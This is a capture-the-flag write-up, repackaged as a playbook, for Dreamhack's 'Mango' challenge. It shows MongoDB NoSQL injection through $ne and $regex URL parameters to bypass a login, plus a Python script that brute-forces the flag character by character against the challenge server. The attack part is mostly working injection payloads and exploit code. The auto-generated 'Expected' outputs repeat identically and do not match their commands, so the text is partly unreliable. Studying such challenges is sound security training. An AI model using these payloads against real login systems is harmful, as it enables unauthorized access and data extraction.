# Mango

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-68227155B38BFE53`
> Repository: korkeep/CTF
> Original path: level2/Mango/README.md
> Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level2/Mango/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** CTF
**Difficulty:** 

## Description

MongoDB에서는 쿼리에서 Regex를 이용, 아래와 같은 형식이 허용됨 이를 이용해서 우회 문제는 우회만 해서는 안되고, DH{32}의 flag를 알아내야함, 그래서 파이썬 코드로 Sovle

## Concept

MongoDB에서는 쿼리에서 Regex를 이용, 아래와 같은 형식이 허용됨 이를 이용해서 우회 문제는 우회만 해서는 안되고, DH{32}의 flag를 알아내야함, 그래서 파이썬 코드로 Sovle

## Objective

Reproduce the documented solution for Mango and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Mango
- Mango (command 2)
- Mango (command 3)

## Tools

python

## Phases

### analysis: Mango

MongoDB에서는 쿼리에서 Regex를 이용, 아래와 같은 형식이 허용됨 이를 이용해서 우회 문제는 우회만 해서는 안되고, DH{32}의 flag를 알아내야함, 그래서 파이썬 코드로 Sovle

```bash
/login?uid[$ne]=guest&upw[$regex]=.*
```

**Expected:** { "uid": { "$regex": ".*" } }

### analysis: Mango (command 2)

MongoDB에서는 쿼리에서 Regex를 이용, 아래와 같은 형식이 허용됨 이를 이용해서 우회 문제는 우회만 해서는 안되고, DH{32}의 flag를 알아내야함, 그래서 파이썬 코드로 Sovle

```bash
/login?uid[$regex]=^ad.in&upw[$regex]=^D.{[a-zA-Z0-9]{32}}
```

**Expected:** { "uid": { "$regex": ".*" } }

### analysis: Mango (command 3)

MongoDB에서는 쿼리에서 Regex를 이용, 아래와 같은 형식이 허용됨 이를 이용해서 우회 문제는 우회만 해서는 안되고, DH{32}의 flag를 알아내야함, 그래서 파이썬 코드로 Sovle

```python
import requests
import string

char = []
char = list(string.digits) + list(string.ascii_lowercase) + list(string.ascii_uppercase)

url = "http://host1.dreamhack.games:16132/login?uid[$regex]=.{5}&upw[$regex]=.{2}"
flag = "\{"

for i in range(32):
    for j in range(len(char)):
        print(url + flag + char[j] + ".{"+str(31-i)+"}" + "\}")
        response = requests.get(url + flag + char[j] + ".{"+str(31-i)+"}"+"\}")
        print(response.text)
        if 'admin' in response.text:
            flag+=char[j]
            break

print(flag+"}")
```

**Expected:** { "uid": { "$regex": ".*" } }

## Source

- Repository: `korkeep/CTF`
- Path: `level2/Mango/README.md`
- Commit: `14176fddd26a19c2e6e1df0c6d245e02762b2aef`
- URL: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level2/Mango/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
